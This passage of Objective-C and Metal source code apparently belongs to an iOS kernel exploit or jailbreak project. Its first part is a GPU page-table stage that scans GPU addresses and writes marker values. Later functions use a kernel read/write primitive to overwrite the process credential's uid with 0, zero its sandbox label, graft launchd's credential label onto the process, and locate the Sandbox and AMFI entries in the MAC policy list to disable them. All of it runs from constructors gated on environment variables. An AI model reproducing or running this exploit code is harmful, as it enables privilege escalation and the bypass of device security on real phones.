                if (vics[0] && vics[0].contents) memset(vics[0].contents, 0, 16384);

                uint64_t ps = [vics[0] setPurgeableState:MTLPurgeableStateEmpty];
                vics[0] = nil;

                if (grp == 1 && !wStarted) {
                    g_v122wrun = 1;
                    pthread_create(&wth, NULL, V122WriterThread, NULL);
                    wStarted = 1;
                }

                int sType[96], sRd[96], sWx[96], sQ[96], sW[96];
                int ns = 0, hitIt = -1;
                uint64_t hitPte[4] = {0,0,0,0};
                char hitIdx[512]; hitIdx[0] = 0;
                for (int it = 0; it < 96; ++it) {
                    uint64_t fw[2]={0}; RawRead(fteAddr, fw, 16);
                    uint64_t q5 = 0;
                    if ((it % 4) == 0 || ((fw[0]>>16)&0xff) == 20) RawRead(pgAddr+40, &q5, 8);
                    else q5 = q5pre;
                    if (ns < 96) {
                        sType[ns] = (int)((fw[0]>>16)&0xff);
                        sRd[ns]   = (int)(fw[1]&0xffffffff);
                        sWx[ns]   = (int)((fw[1]>>32)&0xffffffff);
                        sQ[ns]    = (int)((q5>>16)&0xf);
                        sW[ns]    = (int)(q5&0xffff);
                        ns++;
                    }
                    q5pre = q5;
                    if (((fw[0]>>16)&0xff) == 20) {
                        hitIt = it;
                        uint64_t fTypeAtHit = fw[0];
                        g_v122frun = 0;   // FIRST: stop fault so it cannot munmap this L3 table
                        for (int t = 0; t < 6; ++t) pthread_join(fth[t], NULL);
                        uint64_t fwAfterStop[2]={0}; RawRead(fteAddr, fwAfterStop, 16);
                        // Now fault is stopped and mapping is pinned alive by keepMap.
                        // Let GPU writer keep writing 20ms into the LIVE type=20 page.
                        if (grp != 0) usleep(20000);
                        g_v122wrun = 0;
                        if (wStarted) { pthread_join(wth, NULL); wStarted = 0; }
                        uint64_t *pb = (uint64_t *)malloc(16384);
                        memset(pb, 0, 16384);
                        BOOL bok = RawRead(vpa0 + delta, pb, 16384);
                        int markerHits = 0, ni = 0, nonZero = 0;
                        for (int i = 0; i < 2048; ++i) {
                            if (pb[i]) nonZero++;
                            if (pb[i] == 0xDEADBEEFCAFEBABEULL) {
                                markerHits++;
                                if (ni < 24) { ni += snprintf(hitIdx+ni, sizeof(hitIdx)-ni, "%d,", i); }
                            }
                        }
                        for (int i = 0; i < 4; ++i) hitPte[i] = pb[i];
                        free(pb);
                        uint64_t fwFinal[2]={0}; RawRead(fteAddr, fwFinal, 16);
                        if (ns > 0) { sType[ns-1] = (int)((fwFinal[0]>>16)&0xff); sWx[ns-1]=(int)((fwFinal[1]>>32)&0xffffffff); }
                        if (grp == 3) {
                            uint64_t fullPage[2048]; memset(fullPage, 0, sizeof fullPage);
                            BOOL rFull = RawRead(vpa0 + delta, fullPage, 16384);
                            int nzCnt = 0, nzList[16], nnz = 0;
                            for (int i=0;i<2048;++i) if (fullPage[i]) { nzCnt++; if (nnz<16) nzList[nnz++]=i; }
                            PLog(@"V122 SCAN rFull=%d type=20 PA=%#llx nzCnt=%d firstNZ=%d:%#llx", rFull, (unsigned long long)vpa0, nzCnt, nnz?nzList[0]:-1, nnz? (unsigned long long)fullPage[nzList[0]]:0);
                            NSError *em = nil;
                            MTL4CommandQueueDescriptor *qd = [[MTL4CommandQueueDescriptor alloc] init];
                            id<MTL4CommandQueue> m4q = [dev newMTL4CommandQueueWithDescriptor:qd error:&em];
                            MTL4CommandAllocatorDescriptor *ald = [[MTL4CommandAllocatorDescriptor alloc] init];
                            id<MTL4CommandAllocator> alc = [dev newCommandAllocatorWithDescriptor:ald error:&em];
                            MTL4ArgumentTableDescriptor *ad = [[MTL4ArgumentTableDescriptor alloc] init];
                            ad.maxBufferBindCount = 4;
                            id<MTL4ArgumentTable> at = [dev newArgumentTableWithDescriptor:ad error:&em];
                            NSString *srcS = @"#include <metal_stdlib>\nusing namespace metal;\n"
                              "kernel void scanG(device const ulong* b[[buffer(0)]], device ulong* o[[buffer(1)]], uint g[[thread_position_in_grid]]){\n"
                              "  device const ulong* pg = (device const ulong*)((uint64_t)b + (uint64_t)g * 16384ULL);\n"
                              "  o[g*4+0] = pg[0]; o[g*4+1] = pg[1]; o[g*4+2] = pg[2]; o[g*4+3] = pg[3];\n"
                              "}\n"
                              "kernel void rd4(device const ulong* b[[buffer(0)]], device ulong* o[[buffer(1)]], uint g[[thread_position_in_grid]]){ if(g<4) o[g]=b[g]; }\n";
                            id<MTLLibrary> lS = [dev newLibraryWithSource:srcS options:nil error:&em];
                            id<MTLComputePipelineState> pS = lS ? [dev newComputePipelineStateWithFunction:[lS newFunctionWithName:@"scanG"] error:&em] : nil;
                            id<MTLComputePipelineState> pR = lS ? [dev newComputePipelineStateWithFunction:[lS newFunctionWithName:@"rd4"] error:&em] : nil;
                            id<MTLBuffer> outB = [dev newBufferWithLength:8192 options:MTLResourceStorageModeShared];
                            uint64_t outG = (uint64_t)outB.gpuAddress;
                            PLog(@"V122 SCAN objs m4q=%p pS=%p pR=%p outB=%#llx err=%s", m4q, pS, pR, (unsigned long long)outG, em?em.localizedDescription.UTF8String:"-");
                            uint64_t foundGva = 0;
                            int batchesRun = 0, nonzeroPages = 0;
                            if (m4q && alc && at && pS && outB) {
                                uint64_t scanStart = (gva0 > 0x10000000ULL) ? (gva0 - 0x10000000ULL) : 0x10000000000ULL;
                                for (int b = 0; b < 256; ++b) {
                                    uint64_t baseG = scanStart + (uint64_t)b * 0x400000ULL;
                                    [at setAddress:(MTLGPUAddress)baseG atIndex:0];
                                    [at setAddress:(MTLGPUAddress)outG atIndex:1];
                                    memset(outB.contents, 0, 8192);
                                    id<MTL4CommandBuffer> cb = [dev newCommandBuffer];
                                    [cb beginCommandBufferWithAllocator:alc];
                                    id<MTL4ComputeCommandEncoder> en = [cb computeCommandEncoder];
                                    [en setComputePipelineState:pS];
                                    [en setArgumentTable:at];
                                    [en dispatchThreads:MTLSizeMake(256,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                                    [en endEncoding];
                                    [cb endCommandBuffer];
                                    [m4q commit:&cb count:1 options:nil];
                                    usleep(12000);
                                    batchesRun++;
                                    uint64_t *ob = (uint64_t *)outB.contents;
                                    for (int t = 0; t < 256; ++t) {
                                        uint64_t v0=ob[t*4], v1=ob[t*4+1], v2=ob[t*4+2], v3=ob[t*4+3];
                                        if (v0 || v1 || v2 || v3) {
                                            nonzeroPages++;
                                            if (nnz > 0 && v0 == fullPage[nzList[0]] && (nnz==1 || v1==fullPage[nzList[1]])) {
                                                // verify via KRW PA of found GVA matches vpa0? print match candidates
                                                uint64_t candGva = baseG + (uint64_t)t * 16384ULL;
                                                if (!foundGva) foundGva = candGva;
                                                if (batchesRun < 100 || nonzeroPages < 30)
                                                    PLog(@"V122 SCAN candGva=%#llx q=%016llx/%016llx/%016llx/%016llx", (unsigned long long)candGva, v0, v1, v2, v3);
                                            }
                                        }
                                    }
                                    if (foundGva && b > 4) { /* keep scanning a bit or break after first */ }
                                }
                            }
                            uint64_t gva0vals[4]={0,0,0,0};
                            if (m4q && pR && outB) {
                                [at setAddress:(MTLGPUAddress)gva0 atIndex:0];
                                [at setAddress:(MTLGPUAddress)outG atIndex:1];
                                memset(outB.contents, 0, 8192);
                                id<MTL4CommandBuffer> cb = [dev newCommandBuffer];
                                [cb beginCommandBufferWithAllocator:alc];
                                id<MTL4ComputeCommandEncoder> en = [cb computeCommandEncoder];
                                [en setComputePipelineState:pR];
                                [en setArgumentTable:at];
                                [en dispatchThreads:MTLSizeMake(4,1,1) threadsPerThreadgroup:MTLSizeMake(4,1,1)];
                                [en endEncoding];
                                [cb endCommandBuffer];
                                [m4q commit:&cb count:1 options:nil];
                                usleep(15000);
                                for (int i=0;i<4;++i) gva0vals[i]=((uint64_t*)outB.contents)[i];
                            }
                            PLog(@"V122 SCAN RESULT foundGva=%#llx batches=%d nonzeroPages=%d origGva0[%#llx] mtl4rd=%016llx/%016llx/%016llx/%016llx",
                                 (unsigned long long)foundGva, batchesRun, nonzeroPages, (unsigned long long)gva0, gva0vals[0], gva0vals[1], gva0vals[2], gva0vals[3]);
                            if (foundGva) {
                                int slotEmpty = -1;
                                for (int i=1024; i<1900; ++i) if (fullPage[i] == 0) { slotEmpty = i; break; }
                                if (slotEmpty > 0) {
                                    NSString *src1 = @"#include <metal_stdlib>\nusing namespace metal;\n"
                                      "struct A1 { device ulong* p; };\n"
                                      "kernel void wrSlot(device A1& a[[buffer(0)]], uint gid[[thread_position_in_grid]], constant uint& sl[[buffer(1)]]) { if (gid==0) a.p[sl] = 0xDEADBEEFCAFEBABEULL; }\n";
                                    id<MTLLibrary> l1 = [dev newLibraryWithSource:src1 options:nil error:&em];
                                    id<MTLComputePipelineState> p1 = l1 ? [dev newComputePipelineStateWithFunction:[l1 newFunctionWithName:@"wrSlot"] error:&em] : nil;
                                    id<MTLBuffer> slotBuf = [dev newBufferWithLength:64 options:MTLResourceStorageModeShared];
                                    *(uint32_t*)slotBuf.contents = (uint32_t)slotEmpty;
                                    *(uint64_t*)argb.contents = foundGva;
                                    id<MTLCommandQueue> wq = [dev newCommandQueue];
                                    if (p1) for (int k=0;k<5;++k) {
                                        @autoreleasepool {
                                            id<MTLCommandBuffer> cb = [wq commandBuffer];
                                            id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                                            [en setComputePipelineState:p1];
                                            [en setBuffer:argb offset:0 atIndex:0];
                                            [en setBuffer:slotBuf offset:0 atIndex:1];
                                            [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                                            [en endEncoding];
                                            [cb commit]; [cb waitUntilCompleted];
                                        }
                                    }
                                    uint64_t afterSlot = 0; RawRead(vpa0 + delta + (uint64_t)slotEmpty*8ULL, &afterSlot, 8);
                                    PLog(@"V122 SCAN WRITE TEST foundGva=%#llx slot=%d afterSlot=%#llx (want deadbeefcafebabe)", (unsigned long long)foundGva, slotEmpty, (unsigned long long)afterSlot);
                                }
                            }
                            uint64_t fwScan[2]={0}; RawRead(fteAddr, fwScan, 16);
                            if (ns > 0) sType[ns-1] = (int)((fwScan[0]>>16)&0xff);
                        }
                        uint64_t ne0=0, ne1=0, ne2=0;
                        if (gpuRootPA) {
                            uint64_t l0=(gva0>>36)&0x7ff, l1=(gva0>>25)&0x7ff, l2=(gva0>>14)&0x7ff;
                            RawRead(gpuRootPA + delta + l0*8, &ne0, 8);
                            uint64_t p1 = ne0 & tm;
                            if ((ne0&3)==3 && p1 < 0x10300000000ULL) RawRead(p1 + delta + l1*8, &ne1, 8);
                            uint64_t p2 = ne1 & tm;
                            if ((ne1&3)==3 && p2 < 0x10300000000ULL) RawRead(p2 + delta + l2*8, &ne2, 8);
                        }
                        uint64_t recEnd = V122RecoveryCount();
                        PLog(@"V122 HIT G%d R%d pa=%#llx gva=%#llx it=%d bok=%d marker=%d nonZero=%d fTypeAtHit=%#llx finType=%u gmmu=(%#llx,%#llx,%#llx) rec=%lld->%lld pte=%016llx wcnt=%ld",
                             grp, rnd, (unsigned long long)vpa0, (unsigned long long)gva0, it, bok, markerHits, nonZero,
                             (unsigned long long)fTypeAtHit, (unsigned)((fwFinal[0]>>16)&0xff),
                             (unsigned long long)ne0, (unsigned long long)ne1, (unsigned long long)ne2,
                             (long long)(recEnd-recStart), (long long)recEnd, hitPte[0], g_v122wcnt);
                        break;
                    }
                    usleep(5000);
                }
                g_v122wrun = 0; g_v122frun = 0;
                if (wStarted) pthread_join(wth, NULL);
                for (int t = 0; t < 6; ++t) pthread_join(fth[t], NULL);

                char rle[900]; int rn = 0; rle[0] = 0;
                for (int i = 0; i < ns;) {
                    int j = i + 1;
                    while (j < ns && sType[j]==sType[i] && sRd[j]==sRd[i] && sWx[j]==sWx[i] && sQ[j]==sQ[i] && sW[j]==sW[i]) j++;
                    rn += snprintf(rle+rn, sizeof(rle)-rn, "%st%u/w%u/x%u/q%d:%d", i?",":"", sType[i], sRd[i], sWx[i], sQ[i], j-i);
                    i = j;
                }
                uint64_t fwEnd[2]={0}; RawRead(fteAddr, fwEnd, 16);
                PLog(@"V122 RESREC recEnd=%llu", (unsigned long long)V122RecoveryCount());
                PLog(@"V122 RES G%d R%d ps=%lu cA=%d unwT=%llu pre(t%u wx%u q%d w%d) hitIt=%d finType=%u wcnt=%ld trans: %s",
                     grp, rnd, (unsigned long)ps, cA, unwTicks,
                     (unsigned)((fw0[0]>>16)&0xff), (unsigned)((fw0[1]>>32)&0xffffffff), (int)((q5saved>>16)&0xf), (int)(q5saved&0xffff),
                     hitIt, (unsigned)((fwEnd[0]>>16)&0xff), g_v122wcnt, rle);
                wq2 = nil;
                for (int i=1;i<4;++i) vics[i]=nil;
                vics[0]=nil;
                usleep(50000);
            }
        }
    }
    PLog(@"V122 ALL DONE");
    UATWriteReport(@"stage3_unpin32.log");
    exit(0);
}

static void V122Entry(void)
{
    if (getenv("F86V122") == NULL) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"V122 begin pid=%d", getpid());
            UATWriteReport(@"stage3_unpin32.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"V122 krw_init FAIL %d", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            krw_kread_bulk_session_begin();
            KRWProcessLayout layout = {0};
            if (!krw_process_layout(&layout)) exit(2);
            uint64_t head = 0;
            if (!KReadRawPtr(layout.allproc + slide, &head)) exit(3);
            int32_t selfPid = getpid();
            uint64_t proc = head, selfProc = 0;
            for (int i = 0; proc && i < 4096; ++i) {
                int32_t pid = -1;
                if (!RawRead(proc + layout.procPidOffset, &pid, 4)) break;
                if (pid == selfPid) { selfProc = proc; break; }
                uint64_t nxt = 0; if (!RawRead(proc, &nxt, 8)) break;
                proc = Canon47(nxt);
            }
            if (!selfProc) exit(4);
            uint64_t procRO=0, task=0, map=0, pmap=0;
            RawRead(selfProc + layout.procROOffset, &procRO, 8); procRO = Canon47(procRO);
            RawRead(procRO + 0x8, &task, 8); task = Canon47(task);
            RawRead(task + 0x28, &map, 8); map = Canon47(map);
            RawRead(map + 0x58, &pmap, 8); pmap = Canon47(pmap);
            uint64_t rootVA=0, rootPA=0;
            RawRead(pmap, &rootVA, 8); RawRead(pmap + 8, &rootPA, 8);
            uint64_t delta = rootVA - rootPA;
            uint32_t firstPnum = 0; uint64_t pagesEnd=0, pagesPtr=0;
            RawRead(0xfffffe0007e80000ULL + slide, &firstPnum, 4);
            RawRead(0xfffffe0007e80008ULL + slide, &pagesEnd, 8);
            RawRead(0xfffffe0007e80010ULL + slide, &pagesPtr, 8);
            PLog(@"V122 delta=%#llx firstPnum=%u pagesPtr=%#llx", delta, firstPnum, pagesPtr);
            V122RunAll(slide, delta, firstPnum, pagesPtr);
            exit(0);
        }
    });
}
__attribute__((constructor(141)))
static void V122Ctor(void){ V122Entry(); }

// ================= UcredSpawn: KRW data-plane root + sandbox label bypass =================
static void UCSpawnRunOne(const char *tag, const char *path, NSString *outFile)
{
    unlink(outFile.fileSystemRepresentation);
    pid_t pid = -1;
    posix_spawn_file_actions_t acts;
    posix_spawn_file_actions_init(&acts);
    posix_spawn_file_actions_addopen(&acts, STDOUT_FILENO, outFile.fileSystemRepresentation, O_WRONLY|O_CREAT|O_TRUNC, 0644);
    posix_spawn_file_actions_addopen(&acts, STDERR_FILENO, outFile.fileSystemRepresentation, O_WRONLY|O_CREAT|O_APPEND, 0644);
    char *av[] = { (char *)path, (char *)"ucredtest", NULL };
    int rc = posix_spawn(&pid, path, &acts, NULL, av, environ);
    posix_spawn_file_actions_destroy(&acts);
    int st = 0; pid_t wp = 0;
    if (rc == 0 && pid > 0) {
        for (int i = 0; i < 50; ++i) { wp = waitpid(pid, &st, WNOHANG); if (wp == pid) break; usleep(40000); }
        if (wp != pid) { kill(pid, SIGKILL); waitpid(pid, &st, 0); }
    }
    NSString *out = [NSString stringWithContentsOfFile:outFile encoding:NSUTF8StringEncoding error:nil];
    if (out.length > 200) out = [out substringToIndex:200];
    PLog(@"UCSPAWN %-14s %-40s rc=%d (%s) pid=%d wp=%d st=%#x out=[%@]",
         tag, path, rc, strerror(rc), pid, wp, st, out ?: @"(nil)");
}

static void UCredSpawnEntry(void)
{
    if (getenv("UCRED_SPAWN") == NULL) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"UCSPAWN begin pid=%d uid=%d euid=%d ppid=%d", getpid(), getuid(), geteuid(), getppid());
            EnsureKernelcache();
            if (!EnsureKRW()) { PLog(@"UCSPAWN EnsureKRW fail"); exit(2); }
            KRWInfo info = krw_info();
            BOOL session = info.bulkReadWindowSize != 0 && krw_kread_bulk_session_begin() == KRWStatusOK;
            PLog(@"UCSPAWN krw ready slide=%#llx bulk=%d", info.kernelSlide, session);
            uint64_t slide = info.kernelSlide;
            KRWProcessLayout layout = {0};
            if (!krw_process_layout(&layout)) { PLog(@"UCSPAWN layout fail"); exit(3); }
            uint64_t head = 0;
            if (!KReadPtr(layout.allproc + slide, &head)) { PLog(@"allproc fail"); exit(4); }
            uint64_t selfProc = 0, initProc = 0, cur = Strip(head);
            for (int i = 0; cur && i < 4096; ++i) {
                int32_t p = -1; KRead(cur + layout.procPidOffset, &p, 4);
                if (p == getpid()) selfProc = cur;
                if (p == 1) initProc = cur;
                uint64_t nxt = 0; if (!KReadPtr(cur, &nxt)) break;
                cur = Strip(nxt);
            }
            PLog(@"UCSPAWN selfProc=%#llx initProc=%#llx offsets pid=%u ro=%u roCred=%u label=%u sb=%u",
                 selfProc, initProc, layout.procPidOffset, layout.procROOffset, layout.procROCredOffset, layout.credLabelOffset, layout.labelSandboxOffset);
            if (!selfProc || !initProc) exit(5);

            uint64_t (^getCred)(uint64_t, uint64_t *, uint64_t *) = ^uint64_t(uint64_t proc, uint64_t *labelOut, uint64_t *sbOut) {
                uint64_t ro=0, cred=0, label=0, sb=0;
                KReadPtr(proc + layout.procROOffset, &ro);
                KReadPtr(ro + layout.procROCredOffset, &cred);
                KReadPtr(cred + layout.credLabelOffset, &label);
                if (label) KReadPtr(label + layout.labelSandboxOffset, &sb);
                if (labelOut) *labelOut = Strip(label);
                if (sbOut) *sbOut = Strip(sb);
                return Strip(cred);
            };
            uint64_t selfLabel=0, selfSb=0, initLabel=0, initSb=0;
            uint64_t cred = getCred(selfProc, &selfLabel, &selfSb);
            uint64_t initCred = getCred(initProc, &initLabel, &initSb);
            PLog(@"UCSPAWN cred=%#llx label=%#llx sb=%#llx | initCred=%#llx initLabel=%#llx",
                 cred, selfLabel, selfSb, initCred, initLabel);

            uint64_t cwords[18]; memset(cwords, 0, sizeof cwords);
            KRead(cred, cwords, sizeof cwords);
            char dbuf[900]; int dn=0; dbuf[0]=0;
            int uidOff = -1;
            for (int i = 0; i < 18; ++i) {
                uint32_t lo = (uint32_t)(cwords[i] & 0xffffffff), hi = (uint32_t)(cwords[i] >> 32);
                dn += snprintf(dbuf+dn, sizeof(dbuf)-dn, "%x:%llx ", i*8, (unsigned long long)cwords[i]);
                if (uidOff < 0 && lo == 501) uidOff = i*8;
            }
            PLog(@"UCSPAWN cred dump uidOff=%d: %s", uidOff, dbuf);
            if (uidOff < 0) { PLog(@"UCSPAWN no uid 501"); exit(6); }

            NSString *bundle = NSBundle.mainBundle.bundlePath;
            NSString *jbtool = [bundle stringByAppendingPathComponent:@"jbtool-dev"];
            NSString *tmpDir = [NSTemporaryDirectory() stringByAppendingPathComponent:@"ucsp"];
            [[NSFileManager defaultManager] createDirectoryAtPath:tmpDir withIntermediateDirectories:YES attributes:nil error:nil];
            struct stat stj; int sst = stat(jbtool.fileSystemRepresentation, &stj);
            PLog(@"UCSPAWN jbtool stat=%d size=%lld mode=%#o", sst, (long long)stj.st_size, stj.st_mode & 0777);

            UCSpawnRunOne("baseline_ps", "/bin/ps", [tmpDir stringByAppendingPathComponent:@"base_ps"]);
            UCSpawnRunOne("baseline_jbt", jbtool.UTF8String, [tmpDir stringByAppendingPathComponent:@"base_jbt"]);

            // SAFETY write-back
            uint64_t qOrig = cwords[uidOff/8];
            int rc0 = krw_kwrite64_exact(cred + uidOff, qOrig);
            uint64_t rb0 = 0; KRead(cred + uidOff, &rb0, 8);
            PLog(@"UCSPAWN write-back test cred rc=%d rbOK=%d", rc0, rb0 == qOrig);
            if (rc0 != 0 || rb0 != qOrig) { PLog(@"UCSPAWN abort: cred write unsafe"); if (session) krw_kread_bulk_session_end(); exit(7); }

            // Test A: zero uid fields (only u32==501, preserve neighbors)
            for (int k = 0; k < 3; ++k) {
                int off = uidOff + k*8;
                uint64_t orig = cwords[off/8];
                uint32_t lo = (uint32_t)(orig & 0xffffffff), hi = (uint32_t)(orig >> 32);
                uint64_t nv = ((hi == 501 ? 0 : (uint64_t)hi) << 32) | (lo == 501 ? 0 : (uint64_t)lo);
                if (nv != orig) krw_kwrite64_exact(cred + off, nv);
            }
            PLog(@"UCSPAWN TestA uid0: getuid=%u geteuid=%u", getuid(), geteuid());
            UCSpawnRunOne("uid0_ps", "/bin/ps", [tmpDir stringByAppendingPathComponent:@"u0_ps"]);
            UCSpawnRunOne("uid0_jbt", jbtool.UTF8String, [tmpDir stringByAppendingPathComponent:@"u0_jbt"]);
            for (int k = 0; k < 3; ++k) krw_kwrite64_exact(cred + uidOff + k*8, cwords[(uidOff/8) + k]);
            PLog(@"UCSPAWN TestA restored uid=%u euid=%u", getuid(), geteuid());

            // Test B: zero sandbox slot in label
            if (selfLabel) {
                uint64_t lOrig = 0; KRead(selfLabel + layout.labelSandboxOffset, &lOrig, 8);
                int rcl = krw_kwrite64_exact(selfLabel + layout.labelSandboxOffset, 0);
                uint64_t lrb = 0; KRead(selfLabel + layout.labelSandboxOffset, &lrb, 8);
                PLog(@"UCSPAWN TestB sb slot zero rc=%d rb=%#llx (orig=%#llx)", rcl, lrb, lOrig);
                UCSpawnRunOne("sb0_ps", "/bin/ps", [tmpDir stringByAppendingPathComponent:@"sb0_ps"]);
                UCSpawnRunOne("sb0_jbt", jbtool.UTF8String, [tmpDir stringByAppendingPathComponent:@"sb0_jbt"]);
                krw_kwrite64_exact(selfLabel + layout.labelSandboxOffset, lOrig);
                uint64_t lrb2 = 0; KRead(selfLabel + layout.labelSandboxOffset, &lrb2, 8);
                PLog(@"UCSPAWN TestB restored sb=%#llx", lrb2);
            }

            // Test C: cr_label -> launchd cr_label (plus uid=0 to test root+launchd label)
            if (initLabel && initLabel != selfLabel) {
                int rcc = krw_kwrite64_exact(cred + layout.credLabelOffset, initLabel);
                uint64_t crb = 0; KRead(cred + layout.credLabelOffset, &crb, 8);
                PLog(@"UCSPAWN TestC cr_label->initLabel rc=%d rb=%#llx", rcc, crb);
                UCSpawnRunOne("initlbl_ps", "/bin/ps", [tmpDir stringByAppendingPathComponent:@"il_ps"]);
                UCSpawnRunOne("initlbl_jbt", jbtool.UTF8String, [tmpDir stringByAppendingPathComponent:@"il_jbt"]);
                // also uid=0 with initLabel
                for (int k = 0; k < 3; ++k) {
                    uint64_t orig = cwords[(uidOff/8) + k];
                    uint32_t lo = (uint32_t)(orig & 0xffffffff), hi = (uint32_t)(orig >> 32);
                    uint64_t nv = ((hi == 501 ? 0 : (uint64_t)hi) << 32) | (lo == 501 ? 0 : (uint64_t)lo);
                    if (nv != orig) krw_kwrite64_exact(cred + uidOff + k*8, nv);
                }
                UCSpawnRunOne("root_lbl_ps", "/bin/ps", [tmpDir stringByAppendingPathComponent:@"rl_ps"]);
                UCSpawnRunOne("root_lbl_jbt", jbtool.UTF8String, [tmpDir stringByAppendingPathComponent:@"rl_jbt"]);
                for (int k = 0; k < 3; ++k) krw_kwrite64_exact(cred + uidOff + k*8, cwords[(uidOff/8) + k]);
                krw_kwrite64_exact(cred + layout.credLabelOffset, selfLabel);
                uint64_t crb2 = 0; KRead(cred + layout.credLabelOffset, &crb2, 8);
                PLog(@"UCSPAWN TestC restored cr_label ok=%d uid=%u", crb2 == selfLabel, getuid());
            }

            if (session) krw_kread_bulk_session_end();
            PLog(@"UCSPAWN ALL DONE");
            UATWriteReport(@"stage3_unpin32.log");
            exit(0);
        }
    });
}
__attribute__((constructor(142)))
static void UCredSpawnCtor(void){ UCredSpawnEntry(); }

// ================= MAC policy slot bypass (KRW, non-RO policy_list array) =================
static void MacOffSpawnTest(const char *tag, const char *path, NSString *outFile)
{
    unlink(outFile.fileSystemRepresentation);
    pid_t pid = -1;
    posix_spawn_file_actions_t acts;
    posix_spawn_file_actions_init(&acts);
    posix_spawn_file_actions_addopen(&acts, STDOUT_FILENO, outFile.fileSystemRepresentation, O_WRONLY|O_CREAT|O_TRUNC, 0644);
    posix_spawn_file_actions_addopen(&acts, STDERR_FILENO, outFile.fileSystemRepresentation, O_WRONLY|O_CREAT|O_APPEND, 0644);
    char *av[] = { (char *)path, (char *)"-e", (char *)"id", NULL }; // /bin/ps ignores -e id? keep minimal below
    (void)av;
    char *av2[] = { (char *)path, NULL };
    int rc = posix_spawn(&pid, path, &acts, NULL, av2, environ);
    posix_spawn_file_actions_destroy(&acts);
    int st = 0; pid_t wp = 0;
    if (rc == 0 && pid > 0) {
        for (int i = 0; i < 40; ++i) { wp = waitpid(pid, &st, WNOHANG); if (wp == pid) break; usleep(25000); }
        if (wp != pid) { kill(pid, SIGKILL); waitpid(pid, &st, 0); }
    }
    NSString *out = [NSString stringWithContentsOfFile:outFile encoding:NSUTF8StringEncoding error:nil];
    if (out.length > 220) out = [out substringToIndex:220];
    PLog(@"MACOFF spawn %-12s %-30s rc=%d (%s) pid=%d wp=%d st=%#x exited=%d code=%d sig=%d out=[%@]",
         tag, path, rc, strerror(rc), pid, wp, st, WIFEXITED(st), WIFEXITED(st)?WEXITSTATUS(st):-1, WIFSIGNALED(st)?WTERMSIG(st):0, out ?: @"(nil)");
}

static void MacPolicyOffEntry(void)
{
    if (getenv("MAC_OFF") == NULL) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"MACOFF begin pid=%d uid=%d", getpid(), getuid());
            EnsureKernelcache();
            if (!EnsureKRW()) { PLog(@"MACOFF EnsureKRW fail"); exit(2); }
            KRWInfo info = krw_info();
            uint64_t slide = info.kernelSlide;
            BOOL session = info.bulkReadWindowSize != 0 && krw_kread_bulk_session_begin() == KRWStatusOK;

            uint64_t arrPtr = 0;
            KReadPtr(0xfffffe0007efced0ULL + slide, &arrPtr);
            uint32_t c_ec0 = 0, c_ec4 = 0, c_ebc = 0, c_ecc = 0;
            KRead(0xfffffe0007efcec0ULL + slide, &c_ec0, 4);
            KRead(0xfffffe0007efcec4ULL + slide, &c_ec4, 4);
            KRead(0xfffffe0007efcec8ULL + slide, &c_ecc, 4);
            KRead(0xfffffe0007efcebcULL + slide, &c_ebc, 4);
            PLog(@"MACOFF policy array ptr=%#llx counts ebc=%u ec0=%u ec4=%u ecc=%u", arrPtr, c_ebc, c_ec0, c_ec4, c_ecc);
            if (!arrPtr || arrPtr < 0xfffffe0000000000ULL) { PLog(@"MACOFF bad arrPtr"); exit(3); }

            int maxN = c_ec4 > 0 ? (int)c_ec4 : (int)c_ec0;
            if (maxN < 8 || maxN > 128) maxN = 64;
            int sbIdx = -1, amfiIdx = -1;
            uint64_t entries[64]; memset(entries, 0, sizeof entries);
            KRead(arrPtr, entries, sizeof entries);
            char listBuf[1800]; int ln = 0; listBuf[0] = 0;
            for (int i = 0; i < maxN && i < 64; ++i) {
                uint64_t e = Strip(entries[i]);
                if (!e || (e >> 47) != 0x1ffffULL && (e & 0xffff000000000000ULL) != 0xffff000000000000ULL) {
                    if (e && (e & 0xffff000000000000ULL) != 0xffff000000000000ULL) e = 0;
                }
                if (!e) continue;
                char nm[64]; memset(nm, 0, sizeof nm);
                uint64_t nameP = 0;
                KReadPtr(e, &nameP);
                if (nameP) KRead(nameP, nm, 40);
                nm[39] = 0;
                ln += snprintf(listBuf+ln, sizeof(listBuf)-ln, "[%d]%s:%#llx ", i, nm, (unsigned long long)e);
                if (strcmp(nm, "Sandbox") == 0) sbIdx = i;
                if (strstr(nm, "AppleMobileFileIntegrity") || strcmp(nm, "AMFI") == 0) amfiIdx = i;
            }
            PLog(@"MACOFF entries: %s", listBuf);
            PLog(@"MACOFF found sbIdx=%d amfiIdx=%d", sbIdx, amfiIdx);

            NSString *tmpDir = [NSTemporaryDirectory() stringByAppendingPathComponent:@"macoff"];
            [[NSFileManager defaultManager] createDirectoryAtPath:tmpDir withIntermediateDirectories:YES attributes:nil error:nil];
            NSString *jbtool = [NSBundle.mainBundle.bundlePath stringByAppendingPathComponent:@"jbtool-dev"];
            struct stat stj; int sst = stat(jbtool.fileSystemRepresentation, &stj);
            PLog(@"MACOFF jbtool stat=%d size=%lld mode=%#o", sst, (long long)stj.st_size, stj.st_mode & 0777);

            MacOffSpawnTest("base_ps", "/bin/ps", [tmpDir stringByAppendingPathComponent:@"b_ps"]);
            MacOffSpawnTest("base_jbt", jbtool.UTF8String, [tmpDir stringByAppendingPathComponent:@"b_jbt"]);

            // Check policy array writability via write-back of original qword on sbIdx slot
            if (sbIdx >= 0) {
                uint64_t slotAddr = arrPtr + (uint64_t)sbIdx * 8ULL;
                uint64_t origEntry = 0; KRead(slotAddr, &origEntry, 8);
                int rcw = krw_kwrite64_exact(slotAddr, origEntry);
                uint64_t rbw = 0; KRead(slotAddr, &rbw, 8);
                PLog(@"MACOFF array slot write-back rc=%d rbOK=%d slotAddr=%#llx orig=%#llx", rcw, rbw == origEntry, slotAddr, origEntry);
                if (rcw == 0 && rbw == origEntry) {
